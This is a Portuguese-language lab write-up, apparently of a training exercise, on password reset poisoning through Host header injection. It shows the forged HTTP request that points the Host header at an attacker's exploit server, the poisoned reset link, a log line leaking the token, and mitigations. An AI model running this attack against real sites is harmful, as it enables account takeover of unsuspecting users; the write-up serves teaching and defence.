# Password Reset Poisoning via Host Header Injection

**Visão Geral:** Este write-up detalha a exploração de uma vulnerabilidade de Host Header Injection. Demonstra-se como a confiança indevida da aplicação no cabeçalho `Host` fornecido pelo utilizador permite o envenenamento de links de redefinição de senha, resultando no roubo de tokens e no comprometimento de contas (Account Takeover - ATO).

## 1. Entendendo a Vulnerabilidade

Em infraestruturas web, um único endereço IP pode hospedar vários sites (Virtual Hosts) ou atuar como proxy/balanceador de carga. O cabeçalho HTTP `Host` é utilizado para comunicar ao servidor qual o componente back-end específico que o cliente deseja acessar. 

Sendo o cabeçalho `Host` manipulável pelo cliente, a suposição de que este valor é seguro e inalterável expõe a aplicação a ataques de *Host Header Injection*. Uma das consequências mais críticas dessa falha é o envenenamento de redefinição de senha (*Password Reset Poisoning*).

## 2. Cenário de Teste

Quando um utilizador solicita a recuperação de senha, a aplicação gera um token único vinculado à sua conta e envia-o por e-mail num link (ex: `https://exemplo.com/password/reset?token=1a2b3c4d5e`). 

**A Hipótese:** Se a aplicação utilizar dinamicamente o valor do cabeçalho `Host` da requisição para construir o domínio base desse link absoluto, um atacante pode interceptar a sua própria solicitação (feita em nome da vítima) e alterar o cabeçalho `Host` para um domínio sob o seu controlo (ex: `Host: evil.com`). O objetivo é forçar a aplicação a enviar um e-mail para a vítima com um link apontando para o servidor do atacante, contendo o token válido.

## 3. Passo a Passo da Exploração (PoC)

O alvo da exploração foi a funcionalidade "Forgot password?" de um blog. O objetivo era comprometer a conta do utilizador vítima solicitando uma redefinição de senha em seu nome.

A requisição de recuperação de senha foi interceptada. O cabeçalho `Host` original foi removido e substituído pela URL de um servidor de exploit controlado pelo atacante:

```http
POST /forgot-password HTTP/1.1
Host: exploit-0aa4006a03de3f4880df93cf01c80081.exploit-server.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

username=carlos
```

A aplicação processou a requisição e utilizou o cabeçalho envenenado para gerar a URL. A vítima recebeu um e-mail automático com o seguinte link de recuperação:
https://exploit-0aa4006a03de3f4880df93cf01c80081.exploit-server.net/forgot-password?temp-forgot-password-token=tj8e549b70m72p19i351b2rn8ilwlm7j

Induzida a clicar no link (por engenharia social ou instinto de proteção da conta), a vítima gerou uma requisição GET para o servidor do atacante. Mesmo que o caminho não existisse no servidor malicioso (retornando 404 Not Found), o servidor registrou a atividade e expôs o token no log de acessos:

```
177.37.150.236 2026-02-24 00:50:17 +0000 "GET /forgot-password?temp-forgot-password-token=tj8e549b70m72p19i351b2rn8ilwlm7j HTTP/1.1" 404 "user-agent: Mozilla/5.0..." 
```

De posse do token (tj8e549b70m72p19i351b2rn8ilwlm7j), o atacante reconstruiu o link apontando para o domínio legítimo da aplicação, acessou a página de redefinição e alterou a senha do utilizador vítima, consolidando o Account Takeover (ATO).

## 4. Impacto e Mitigação (Remediation)
A exploração revelou que a aplicação construía URLs absolutas concatenando variáveis dinâmicas (como $_SERVER['HOST'] em PHP) em vez de utilizar referências estáticas e seguras.

**Estratégias de Mitigação (Blue Team):**

1. **Domínios Estáticos em Configuração:** A aplicação nunca deve confiar no cabeçalho Host para gerar links de e-mail. O domínio base deve ser definido manualmente num ficheiro de configuração do servidor ou variável de ambiente, e a aplicação deve referenciar esse valor absoluto ao montar as URLs.

2. **Whitelist de Cabeçalhos Host:** O servidor web (ou proxy reverso/WAF) deve validar o cabeçalho Host da requisição de entrada contra uma lista restrita de domínios permitidos (whitelist). Requisições com cabeçalhos não reconhecidos devem ser rejeitadas (400 Bad Request ou 403 Forbidden) antes de atingirem a lógica da aplicação.